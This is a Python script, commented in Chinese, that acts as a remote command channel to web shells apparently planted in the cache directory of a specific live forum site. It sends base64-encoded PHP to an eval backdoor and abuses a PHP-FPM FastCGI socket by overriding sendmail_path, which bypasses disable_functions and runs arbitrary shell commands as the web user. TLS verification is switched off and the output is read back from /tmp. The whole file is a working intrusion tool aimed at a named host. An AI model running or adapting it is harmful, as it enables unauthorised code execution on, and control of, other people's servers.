#!/usr/bin/env python3
"""bbs26 / 78968100 (154.40.42.19) 命令通道

链路（实测可复现）：
  A) POST zz19.php  body c=<base64(PHP)>   —— 本质 <?php eval(base64_decode($_POST[c]));?>
  B) GET  zzfcgi19.php?cmd=<shell>&tag=<id>
     → FastCGI 直连 /tmp/php-cgi-54.sock，PHP_ADMIN_VALUE 改 sendmail_path，
       触发 mail() 绕过 disable_functions，由 www(1000) 执行，输出落 /tmp/<tag>_out
  C) 回到 A 用 file_get_contents 同步读回

注意：
  * /tmp/<tag>_probe.php 是 FPM 的 auto_prepend 探针，响应前会打
    "MD5=…\nMAIL=true\nOUT=<b64>"，所以只取自己切出来的段；
  * tag 必须唯一（cat 是异步的，旧 tag 会读到上次残留）；
  * 命令首行建议先 export PATH，目标机 gcc 否则找不到 cc1/ld。

用法:
  python3 zz.py 'id'
  python3 zz.py 'export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; cd /tmp && gcc -v'
"""
import base64
import ssl
import sys
import time
import urllib.parse
import urllib.request

BASE = "https://bbs26.78968100.xyz/bbs"
SHELL = BASE + "/data/bbscache/zz19.php"
FCGI = BASE + "/data/bbscache/zzfcgi19.php"

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 zz"}


def php(code, timeout=90):
    """在 zz19.php 里 eval 一段 PHP（base64 传参，必须 POST）。"""
    payload = base64.b64encode(code.encode("utf-8")).decode()
    data = urllib.parse.urlencode({"c": payload}).encode()
    req = urllib.request.Request(SHELL, data=data, headers=UA)
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        return r.read().decode("utf-8", "replace")


def fcgi(params, timeout=90):
    url = FCGI + "?" + urllib.parse.urlencode(params)
    req = urllib.request.Request(url, headers=UA)
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        return r.read().decode("utf-8", "replace")


def run(cmd, tag=None, tries=8, delay=2.0):
    tag = tag or ("t%d" % (int(time.time() * 1000) % 100000000))
    fcgi({"cmd": cmd, "tag": tag})
    last = ""
    for _ in range(tries):
        time.sleep(delay)
        body = php("echo '<<<'; echo (string)@file_get_contents('/tmp/%s_out'); echo '>>>';" % tag)
        out = body.split("<<<", 1)[1].split(">>>", 1)[0] if "<<<" in body else body
        if out.strip():
            return out
        last = out
    return last or "[no output]"


if __name__ == "__main__":
    print(run(sys.argv[1] if len(sys.argv) > 1 else "id"), end="")
